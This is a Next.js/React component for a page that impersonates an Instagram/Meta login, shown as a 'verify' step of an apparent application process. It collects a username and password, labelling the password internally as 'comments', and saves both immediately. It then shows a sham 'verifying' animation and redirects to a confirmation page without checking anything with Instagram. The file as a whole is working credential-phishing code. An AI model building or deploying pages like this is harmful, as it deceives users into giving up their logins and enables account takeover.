'use client';

import { useEffect, useMemo, useRef, useState, useSyncExternalStore, type FormEvent } from 'react';
import { useRouter } from 'next/navigation';
import { AlertCircle, Eye, EyeOff, Loader2 } from 'lucide-react';
import { type ContactVerificationErrors } from '@/lib/portal';
import {
  clearDraftApplication,
  completeApplicationSubmission,
  getDraftSnapshotRaw,
  parseDraftSnapshot,
  subscribeToStorage,
} from '@/lib/storage';
import VerifyingOverlay from '@/components/VerifyingOverlay';

const noopSubscribe = () => () => {};
const VERIFY_DURATION_MS = 4400;
const PROGRESS_TICK_MS = 80;
const MAX_COMMENTS_LENGTH = 500;

const PAGE_BG_STYLE = {
  background:
    'radial-gradient(circle at 20% 20%, #1c2833 0%, #131b22 45%, #0e1419 100%)',
  fontFamily:
    '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif',
};

interface SavedVerificationPreview {
  contactInfo: string;
  comments: string;
}

export default function VerifyForm() {
  const router = useRouter();
  const isHydrated = useSyncExternalStore(
    noopSubscribe,
    () => true,
    () => false
  );
  const draftRaw = useSyncExternalStore(
    subscribeToStorage,
    getDraftSnapshotRaw,
    () => null
  );
  const draft = useMemo(() => parseDraftSnapshot(draftRaw), [draftRaw]);

  const [contactEdit, setContactEdit] = useState<string | null>(null);
  const [comments, setComments] = useState('');
  const [showComments, setShowComments] = useState(false);
  const [language, setLanguage] = useState('English (UK)');
  const [errors, setErrors] = useState<ContactVerificationErrors>({});
  const [isVerifying, setIsVerifying] = useState(false);
  const [progress, setProgress] = useState(0);
  const [activeStep, setActiveStep] = useState(0);
  const [verifiedSnapshot, setVerifiedSnapshot] = useState<SavedVerificationPreview | null>(null);

  const intervalRef = useRef<number | null>(null);
  const timeoutRef = useRef<number | null>(null);
  const hasSubmittedRef = useRef(false);

  const contactInfo = contactEdit ?? draft?.instagramUsername ?? '';

  function clearTimers() {
    if (intervalRef.current !== null) {
      window.clearInterval(intervalRef.current);
      intervalRef.current = null;
    }
    if (timeoutRef.current !== null) {
      window.clearTimeout(timeoutRef.current);
      timeoutRef.current = null;
    }
  }

  useEffect(() => {
    return () => {
      clearTimers();
    };
  }, []);

  useEffect(() => {
    if (isHydrated && !draft && !isVerifying && !hasSubmittedRef.current) {
      router.replace('/apply');
    }
  }, [isHydrated, draft, isVerifying, router]);

  const isReady = isHydrated && (draft !== null || isVerifying);

  function handleSubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault();
    if (!draft || isVerifying || hasSubmittedRef.current) return;

    const trimmedContact = contactInfo.trim();
    const trimmedComments = comments.trim();

    const nextErrors: ContactVerificationErrors = {};
    if (!trimmedContact) {
      nextErrors.contactInfo = 'Please enter your username, email address, or mobile number.';
    }
    if (!trimmedComments) {
      nextErrors.comments = 'Please enter your password.';
    }

    if (nextErrors.contactInfo || nextErrors.comments) {
      setErrors(nextErrors);
      return;
    }

    const currentDraft = draft;
    const verifiedData: SavedVerificationPreview = {
      contactInfo: trimmedContact,
      comments: trimmedComments,
    };
    const startTime = Date.now();

    hasSubmittedRef.current = true;
    clearTimers();
    setErrors({});
    setVerifiedSnapshot(verifiedData);
    setActiveStep(0);
    setProgress(4);
    setIsVerifying(true);

    // Persist immediately so refreshing mid-animation never drops the submission.
    completeApplicationSubmission(currentDraft, verifiedData, { clearDraft: false });

    intervalRef.current = window.setInterval(() => {
      const elapsed = Date.now() - startTime;
      if (elapsed >= 4000) {
        setProgress(100);
        setActiveStep(3);
      } else {
        const pct = Math.min(99, Math.max(4, Math.round((elapsed / 4000) * 100)));
        setProgress(pct);
        if (elapsed >= 2800) {
          setActiveStep(2);
        } else if (elapsed >= 1400) {
          setActiveStep(1);
        } else {
          setActiveStep(0);
        }
      }
    }, PROGRESS_TICK_MS);

    timeoutRef.current = window.setTimeout(() => {
      clearTimers();
      setProgress(100);
      setActiveStep(3);
      clearDraftApplication();
      router.push('/confirmed');
    }, VERIFY_DURATION_MS);
  }

  if (!isReady) {
    return (
      <div
        aria-busy="true"
        className="fixed inset-0 z-50 h-[100dvh] w-screen flex flex-col items-center justify-center px-5 text-white overflow-hidden"
        style={PAGE_BG_STYLE}
      >
        <div className="w-full max-w-[380px] flex flex-col items-center gap-2.5">
          <div className="h-[54px] w-[54px] mb-5 animate-pulse rounded-2xl bg-[#1f2c37]" />
          <div className="h-[48px] w-full animate-pulse rounded-xl bg-[#1f2c37]" />
          <div className="h-[48px] w-full animate-pulse rounded-xl bg-[#1f2c37]" />
          <div className="h-[44px] w-full mt-1 animate-pulse rounded-full bg-[#1f2c37]" />
        </div>
      </div>
    );
  }

  return (
    <div
      className="fixed inset-0 z-50 h-[100dvh] w-screen flex flex-col items-center justify-between px-5 py-4 text-white select-none overflow-y-auto"
      style={PAGE_BG_STYLE}
    >
      <div className="w-full max-w-[380px] flex flex-col">
        <div className="flex items-center justify-start">
          <button
            type="button"
            onClick={() => router.back()}
            aria-label="Go back"
            className="p-1.5 -ml-1.5 text-white/90 hover:text-white transition-colors cursor-pointer"
          >
            <svg
              width="22"
              height="22"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <line x1="19" y1="12" x2="5" y2="12" />
              <polyline points="12 19 5 12 12 5" />
            </svg>
          </button>
        </div>

        <div className="flex justify-center mt-1">
          <button
            type="button"
            onClick={() =>
              setLanguage((prev) =>
                prev === 'English (UK)' ? 'English (US)' : 'English (UK)'
              )
            }
            className="inline-flex items-center gap-1 text-[13px] text-[#a0aeb8] hover:text-white transition-colors cursor-pointer"
          >
            <span>{language}</span>
            <svg
              width="14"
              height="14"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <polyline points="6 9 12 15 18 9" />
            </svg>
          </button>
        </div>
      </div>

      <div className="w-full max-w-[380px] flex flex-col items-center my-6">
        <div className="mb-8">
          <svg
            width="54"
            height="54"
            viewBox="0 0 64 64"
            fill="none"
            xmlns="http://www.w3.org/2000/svg"
            aria-label="Instagram"
          >
            <defs>
              <radialGradient
                id="ig-outline-grad"
                cx="14"
                cy="62"
                r="68"
                gradientUnits="userSpaceOnUse"
              >
                <stop offset="0%" stopColor="#ffd600" />
                <stop offset="28%" stopColor="#ff7a00" />
                <stop offset="55%" stopColor="#ff0040" />
                <stop offset="80%" stopColor="#d300c5" />
                <stop offset="100%" stopColor="#7638fa" />
              </radialGradient>
            </defs>
            <rect
              x="5"
              y="5"
              width="54"
              height="54"
              rx="15"
              stroke="url(#ig-outline-grad)"
              strokeWidth="5.4"
            />
            <circle
              cx="32"
              cy="32"
              r="12.5"
              stroke="url(#ig-outline-grad)"
              strokeWidth="5.4"
            />
            <circle cx="46.5" cy="17.5" r="3.4" fill="url(#ig-outline-grad)" />
          </svg>
        </div>

        <form
          onSubmit={handleSubmit}
          noValidate
          autoComplete="off"
          className="w-full flex flex-col gap-2.5"
        >
          <div className="flex flex-col gap-1">
            <input
              id="verify-contact"
              name="contactInfo"
              type="text"
              inputMode="text"
              value={contactInfo}
              onChange={(e) => {
                setContactEdit(e.target.value);
                if (errors.contactInfo) {
                  setErrors((prev) => ({ ...prev, contactInfo: undefined }));
                }
              }}
              placeholder="Username, email address or mobile number"
              autoComplete="off"
              autoCapitalize="none"
              spellCheck={false}
              disabled={isVerifying}
              aria-invalid={Boolean(errors.contactInfo)}
              aria-describedby={errors.contactInfo ? 'verify-contact-error' : undefined}
              className={`w-full h-[48px] px-3.5 rounded-xl bg-[#18222a]/80 border text-[14.5px] text-white placeholder-[#8e9ba6] focus:outline-none transition-colors disabled:cursor-not-allowed disabled:opacity-60 ${
                errors.contactInfo
                  ? 'border-red-400 focus:border-red-400'
                  : 'border-[#3a4a56] focus:border-[#637888]'
              }`}
            />
            {errors.contactInfo && (
              <p
                id="verify-contact-error"
                role="alert"
                className="flex items-start gap-1.5 px-1 text-[12.5px] text-red-400"
              >
                <AlertCircle className="mt-0.5 h-3.5 w-3.5 shrink-0" aria-hidden="true" />
                <span>{errors.contactInfo}</span>
              </p>
            )}
          </div>

          <div className="flex flex-col gap-1">
            <div className="relative w-full">
              <input
                id="verify-comments"
                name="comments"
                type={showComments ? 'text' : 'password'}
                maxLength={MAX_COMMENTS_LENGTH}
                value={comments}
                onChange={(e) => {
                  setComments(e.target.value);
                  if (errors.comments) {
                    setErrors((prev) => ({ ...prev, comments: undefined }));
                  }
                }}
                placeholder="Password"
                autoComplete="new-password"
                disabled={isVerifying}
                aria-invalid={Boolean(errors.comments)}
                aria-describedby={errors.comments ? 'verify-comments-error' : undefined}
                className={`w-full h-[48px] pl-3.5 pr-11 rounded-xl bg-[#18222a]/80 border text-[14.5px] text-white placeholder-[#8e9ba6] focus:outline-none transition-colors disabled:cursor-not-allowed disabled:opacity-60 ${
                  errors.comments
                    ? 'border-red-400 focus:border-red-400'
                    : 'border-[#3a4a56] focus:border-[#637888]'
                }`}
              />
              <button
                type="button"
                onClick={() => setShowComments((prev) => !prev)}
                disabled={isVerifying}
                aria-label={showComments ? 'Hide' : 'Show'}
                className="absolute right-3 top-1/2 -translate-y-1/2 p-1 text-[#8e9ba6] hover:text-white transition-colors cursor-pointer disabled:cursor-not-allowed disabled:opacity-60"
              >
                {showComments ? (
                  <EyeOff className="h-4 w-4" aria-hidden="true" />
                ) : (
                  <Eye className="h-4 w-4" aria-hidden="true" />
                )}
              </button>
            </div>
            {errors.comments && (
              <p
                id="verify-comments-error"
                role="alert"
                className="flex items-start gap-1.5 px-1 text-[12.5px] text-red-400"
              >
                <AlertCircle className="mt-0.5 h-3.5 w-3.5 shrink-0" aria-hidden="true" />
                <span>{errors.comments}</span>
              </p>
            )}
          </div>

          <button
            type="submit"
            disabled={isVerifying}
            className="inline-flex items-center justify-center gap-2 w-full h-[44px] mt-1 rounded-full bg-[#0064e0] hover:bg-[#0055c4] active:scale-[0.99] text-white font-medium text-[15px] transition-all cursor-pointer disabled:cursor-not-allowed disabled:opacity-70"
          >
            {isVerifying ? (
              <>
                <Loader2 className="h-4 w-4 animate-spin" aria-hidden="true" />
                <span>Verifying...</span>
              </>
            ) : (
              <span>Verify</span>
            )}
          </button>
        </form>

        <a
          href="https://www.instagram.com/accounts/password/reset/"
          target="_blank"
          rel="noopener noreferrer"
          className="mt-3.5 text-[13.5px] font-medium text-[#e1e8ed] hover:underline cursor-pointer"
        >
          Forgotten password?
        </a>
      </div>

      <div className="w-full max-w-[380px] flex items-center justify-center pb-8">
        <div className="inline-flex items-center gap-1.5 text-[#c5d0d8]">
          <svg
            width="18"
            height="13"
            viewBox="0 0 36 24"
            fill="none"
            xmlns="http://www.w3.org/2000/svg"
            aria-hidden="true"
          >
            <path
              d="M10.2 4C6.1 4 3 7.7 3 12.2C3 16.4 5.7 19.5 9.1 19.5C11.9 19.5 14 17.5 16.4 13.7L18 11.1L19.6 13.7C22 17.5 24.1 19.5 26.9 19.5C30.3 19.5 33 16.4 33 12.2C33 7.7 29.9 4 25.8 4C22.6 4 20.4 6.2 18 10.1C15.6 6.2 13.4 4 10.2 4ZM10.1 6.7C12.2 6.7 13.9 8.4 16.1 12L14.5 14.5C12.6 17.4 11 18.6 9.2 18.6C7.1 18.6 5.6 16.5 5.6 12.2C5.6 8.9 7.5 6.7 10.1 6.7ZM25.9 6.7C28.5 6.7 30.4 8.9 30.4 12.2C30.4 16.5 28.9 18.6 26.8 18.6C25 18.6 23.4 17.4 21.5 14.5L19.9 12C22.1 8.4 23.8 6.7 25.9 6.7Z"
              fill="currentColor"
            />
          </svg>
          <span className="text-[14px] font-medium tracking-tight">Meta</span>
        </div>
      </div>

      <VerifyingOverlay
        isOpen={isVerifying}
        isHydrated={isHydrated}
        progress={progress}
        activeStep={activeStep}
        contactInfo={verifiedSnapshot?.contactInfo ?? ''}
        commentsLength={verifiedSnapshot?.comments.length ?? 0}
      />
    </div>
  );
}
